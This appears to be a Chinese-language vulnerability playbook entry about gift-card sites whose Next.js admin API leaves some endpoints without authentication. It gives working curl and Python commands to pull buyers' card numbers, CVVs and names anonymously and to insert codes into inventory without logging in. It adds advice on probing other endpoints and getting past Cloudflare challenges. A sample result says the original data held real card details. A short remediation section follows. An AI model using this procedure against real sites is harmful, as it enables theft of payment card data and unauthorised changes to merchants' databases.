# 礼卡站（Next.js + /api/admin/*）鉴权不一致：匿名读订单支付卡 PII + 匿名写库存

## 一、缺陷本质
同域同一 `/api/*` 前缀下鉴权不是统一的：管理面大部分接口要求 `Authorization: Bearer <token>`
（正常 401/UNAUTHORIZED 拒绝），但**个别端点漏挂鉴权中间件**，匿名即可读/写。
典型表现就是「拿一个被拒绝的接口做对照组，再拿一个 200 的接口判漏挂」。

## 二、前置条件 / 指纹
- 礼卡/兑换卡站，Next.js 前端（`/admin/login` SPA）+ 后端 `/api/admin/*` JSON。
- 后台登录：`POST /api/admin/auth/login {"username","password"}` → `data.token`，
 之后请求带 `Authorization: Bearer <token>`（弱口令本身见同类条目）。
- 本漏洞**不需要任何凭据**，无需登录态。
- 所有请求 `curl --noproxy '*'`（DNS 被 fake-ip/代理劫持时）＋常规浏览器 UA。

## 三、复现命令
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
B='https://<target-域名>'

# 1) 匿名读统计接口 → 检查是否泄露订单 + 买家支付卡 PII
curl -s --noproxy '*' -A "$UA" "$B/api/admin/stats" -o stats.json -w '%{http_code} %{size_download}\n'
python3 -c "import json;d=json.load(open('stats.json'));print(json.dumps(d.get('data',{}).get('recentOrders',[])[:1],ensure_ascii=False,indent=2))"
# 命中特征：recentOrders[].cardInfo = {cardNumber, cvv, cardHolder, expiryDate}

# 2) 负控：同域其他接口应有鉴权（证明是漏挂而非全局无鉴权）
curl -s --noproxy '*' -A "$UA" "$B/api/orders" # 期望 401 / UNAUTHORIZED
curl -s --noproxy '*' -A "$UA" "$B/api/admin/auth/check" # 期望 401 / authenticated=false

# 3) 匿名写库存（写面漏挂）——务必只写探针串，不写真实可用码
PROBE="$(date +%s)-DO-NOT-SELL"
curl -s --noproxy '*' -A "$UA" -X POST "$B/api/admin/keys" \
 -H 'Content-Type: application/json' \
 -d "{\"skuId\":\"<skuId>\",\"rawCodes\":\"$PROBE\"}"
# 命中：200 {"success":true,"data":{"success":true,"insertedCount":1}}

# 4) 匿名回读确认落库
curl -s --noproxy '*' -A "$UA" "$B/api/admin/keys" | grep -o "$PROBE" -m1
```

## 四、判据
- 成立：`/api/admin/stats` 匿名 200 且 body 出现 `cardInfo.cardNumber` / `cvv` 等支付卡字段
 （连续多次请求响应体积/内容一致 → 可复现，不是缓存偶发）。
- 鉴权不一致成立：对照组 `/api/orders`、`/api/admin/auth/check` 匿名被 401/拒绝，而 stats/keys 匿名放行。
- 写面成立：`POST /api/admin/keys` 匿名回 `insertedCount>=1`，且匿名 `GET /api/admin/keys` 能回读到刚写串、状态 AVAILABLE。
- 必带负控，否则分不清「全局无鉴权」还是「个别漏挂」。

## 五、失败 / 常见原因
- stats 返回 401/403：该实例未漏挂，换其他 `/api/admin/*` 端点逐个试（stats/settings/keys/withdrawals 等，方法名从前端 chunk grep）。
- 200 但无 recentOrders/cardInfo：站点确实无订单，需另找有订单的数据面（导出/对账接口）。
- POST keys 回 400/422：skuId 非法或字段名不同（先读 `GET /api/admin/keys` 列表拿真实 skuId 与字段形态）。
- 回 200 但 insertedCount=0：码重复/已存在的去重逻辑，换唯一探针串。
- Cloudflare 挑战/5xx：换正常 UA、降频；必要时按前端 chunk 核对真实字段名。
- **写入 ≠ 可用资产**：本站多为白牌/无真实货源，自灌码是伪码，不能当真实库存或资金产出。

## 六、典型命中样例（原始数据形态，已做脱敏说明）
- stats 匿名 200，2182B，`data.totalOrders=3`，
 `recentOrders[0].cardInfo={"cardNumber":"4751 2800 … 5678","cvv":"***","cardHolder":"<姓名>","expiryDate":"05/29"}`（原文为真实值与明文 CVV）。
- 对照 `/api/orders` 匿名 → `{"success":false,"error":{"code":"UNAUTHORIZED","message":"拒绝访问：您没有权限查看系统全量订单与敏感支付数据…"}}`。
- `POST /api/admin/keys {"skuId":"gp-us-10","rawCodes":""}` → `{"success":true,"data":{"success":true,"insertedCount":1}}`，
 回读得 `KEY-<skuId>-<rand>-001 status=AVAILABLE`。

## 七、修复要点（供报告写建议）
- 统一在 `/api/*` 前挂鉴权中间件，避免单点遗漏（白名单式开放仅限明确公开端点）。
- 敏感支付字段（PAN/CVV）应加密存储且永不出现在任何列表/统计接口；CVV 严禁落库。
- 写接口（keys/库存/商品）加鉴权 + CSRF/来源校验 + 审计日志。
